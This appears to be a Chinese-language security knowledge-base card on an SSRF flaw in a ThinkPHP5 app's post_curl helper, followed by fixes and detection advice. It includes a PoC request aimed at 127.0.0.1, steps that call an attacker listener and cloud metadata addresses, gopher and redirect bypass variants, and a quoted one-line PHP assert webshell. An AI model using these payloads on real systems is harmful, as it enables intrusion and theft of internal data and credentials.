---
id: web-generic-ssrf-thinkphp5-api-post-curl-unfiltered-url
title: ThinkPHP5 微盘 Api::post_curl 未过滤 url 的 SSRF：可控 URL 进入 curl_init/curl_exec 向内网发 POST（关闭证书校验）
type: scenario
domain: web
path: web/generic/ssrf
technique: thinkphp5-curl-post-helper-unfiltered-url-ssrf
tags:
- php
- thinkphp5
- ssrf
- curl
- source-audit
- internal-network
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:14:35+08:00'
  notes: 已对照原文核对：Api::post_curl 将 $url 直接传入 curl_init，CURLOPT_CUSTOMREQUEST POST、POSTFIELDS=$data、SSL_VERIFYPEER=false、RETURNTRANSFER=true，无 scheme/host/端口过滤，与原文代码一致。截图02实际验证为 url=file:///C:/Users/acer/Desktop/ox.txt，响应回显本地文件内容（<?php echo "x"; assert($_POST[1]); ?>），说明该控制器会输出 curl 返回值，构成可回显的 full-read SSRF（至少 file:// 可读）；卡片原描述不回显/外部地址验证与原文截图不符，已修正为可回显 full-read 并注明 file:// 证据。与既有 Go exec curl gopher、后台采集 curl 卡入口/语言不同，判 new。原文未标版本/CVE，affected_versions 为空。未在真实目标复测。
url: /docs/web/generic/ssrf/web-generic-ssrf-thinkphp5-api-post-curl-unfiltered-url/
draft: false
kb_aliases:
- post_curl SSRF
- ThinkPHP5 curl SSRF
- 微盘 SSRF
- 未过滤 URL curl_exec
- CURLOPT_SSL_VERIFYPEER false SSRF
---

## 一句话结论

ThinkPHP5 微盘应用的 `Api::post_curl($url,$data)` 把调用方传入的 `$url` 直接交给 `curl_init()`/`curl_exec()`，并以 POST 发送 `$data`，同时 `CURLOPT_SSL_VERIFYPEER=false`、未限制协议/主机/端口；一旦控制器把用户可控参数作为 `$url` 传入（源码审计发现该 helper 被业务用于请求外部接口），攻击者即可让服务器向任意内网地址发起 POST 请求，探测/打击内网 HTTP 服务或访问云元数据等内部资源。

## 原理

- **SSRF 原语**：`curl_init($url)` 接受任意用户提供的 URL（http/https/ftp/gopher/file 等，取决于 libcurl 编译选项），`CURLOPT_POSTFIELDS` 让请求带可控 body，`CURLOPT_RETURNTRANSFER=true` 把响应作为返回值交回调用方；若控制器直接输出该返回值（原文的 `Api::post_curl` 动作即如此），则构成可回显的 full-read SSRF，`CURLOPT_SSL_VERIFYPEER=false` 使自签名/内部 TLS 服务也能连。
- **为什么不安全**：代码没有 scheme 白名单、没有解析后 IP 的私网/回环过滤、没有端口限制，也没有把 host 固定到业务域名；`$url` 若来自 `input()`/请求参数（审计中该 helper 的用途就是转发 API 请求），攻击者即可指定 `http://127.0.0.1:<port>/...`、`http://169.254.169.254/...`、内网网段地址等。
- **POST + body 的威力**：相比只能 GET 的 SSRF，可控 POST body 可直接调用只接受 POST 的内部 API（管理接口、消息队列 HTTP 网关、Elasticsearch `/_bulk` 等），也可按目标协议构造请求体；若 libcurl 支持 gopher，还能封装任意 TCP 流量。
- **关闭证书校验的影响**：`SSL_VERIFYPEER=false` 让攻击者无需为目标内部 TLS 证书提供可信链即可连通，扩大对内部 HTTPS 服务的可达性；同时也意味着中间人风险。
- **可达性前提**：该 helper 本身只是“坏函数”，必须存在业务控制器把外部输入作为 `$url` 传入；源码审计中这类“统一 HTTP 请求工具类”常被多处调用，需确认至少一个未授权/低权限入口可控 `$url`。

## 触发条件

- 目标存在该 `post_curl` 实现或其等价的无过滤 curl 封装，并且有控制器/接口把用户可控参数作为 `$url` 传入。
- 触发入口可从攻击者网络访问（未登录或低权限均可）。
- 目标服务器能访问内网/元数据地址（无出站隔离），且目标端口对服务器开放。
- 需要回显时依赖调用方把 `$result` 返回给前端；无回显时仍可做端口探测（响应时间/错误差异）与有副作用的内部请求。

## 利用步骤

1. 源码审计定位 `post_curl` 及其调用点，确认哪个路由的 `$url` 可控、`$data` 是否可控。
2. 用外部可控监听器验证 SSRF：提交 `url=http://<attacker>:<port>/`，观察监听器收到来自目标服务器的 POST 与 body。
3. 探测内网：替换为 `http://127.0.0.1:<port>/`、内网网段常见端口（80/8080/6379/9200/2375 等），按响应时间/返回内容/错误差异判断开放情况。
4. 访问云元数据（若为云主机且元数据服务允许 POST/无特殊头要求）：`http://169.254.169.254/...`；不同云厂商要求不同（部分需 GET 或特定 Header，本 helper 固定 POST，需按实际验证）。
5. 对接受的内部 HTTP API 构造 POST body 执行操作（如写入、任务触发）；授权测试范围内验证后停止。

## PoC

```http
POST /index/api/<action> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

url=http://127.0.0.1:8080/internal/health&data={"test":1}
```

对应源码（原文审计片段）：

```php
public function post_curl($url, $data){
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, "POST");
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    ...
    return $result;
}
```

说明：原文用 `url=file:///C:/Users/acer/Desktop/ox.txt` 验证，响应直接回显了该本地文件内容（截图 02，返回 `<?php echo "x"; assert($_POST[1]); ?>`），证明至少 `file://` 协议可读本地文件且结果会回显；向内网发起 HTTP POST 同理。未在真实目标复跑，具体路由与参数名以审计结果为准。

## 变体与关联

- **协议变体**：`gopher://host:port/_<payload>` 可在 libcurl 支持时封装 Redis/其它 TCP 协议；`dict://`、`file://` 取决于 libcurl 选项；若禁用了非常规协议，则退回纯 HTTP SSRF。
- **绕过变体**：即使后续加了域名白名单，也可用 DNS rebinding、302 跳转（本 helper 未开 `FOLLOWLOCATION`，需调用方另行跟随）、`@`/短链接/十进制 IP 等形式；核心仍是解析后未校验实际 IP。
- **关联卡**：`[[web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend]]`（gopher 打 FPM）、`[[web-generic-ssrf-https-prefix-check-302-gopher-fastcgi]]`、`[[cloud/...]]` 云元数据相关卡；本卡是 ThinkPHP5 源码审计中“统一 curl 请求函数未过滤 URL”的基础 SSRF 模式。
- **影响升级**：若内网存在 Redis/Elasticsearch/Docker API/云元数据，可进一步写文件、RCE 或窃取临时凭证；无回显时优先找有副作用的内部接口。

## 检测与防御

- **修复**：对 `$url` 做严格 allowlist（scheme 仅 https、host 限定业务域名/固定 IP、端口白名单）；解析 DNS 后校验 IP 不属于私网/回环/链路本地/元数据网段，并防 DNS rebinding；禁止非常规协议；`CURLOPT_SSL_VERIFYPEER=true` 并配置 CA。
- **架构**：出站代理统一收口（只允许白名单域名），Web 服务器禁止直连内网管理面与元数据地址；云主机启用 IMDSv2/限制元数据访问。
- **检测**：应用服务器对私网地址、169.254.169.254、非常规端口的出站请求；从 Web 进程发起的内网扫描特征；`curl` 相关日志/审计中的外部可控 URL；外部 DNS/HTTP 回调。
- **加固**：最小权限运行 Web 服务；对统一 HTTP 客户端封装做安全评审，避免“一个坏函数被全站复用”。
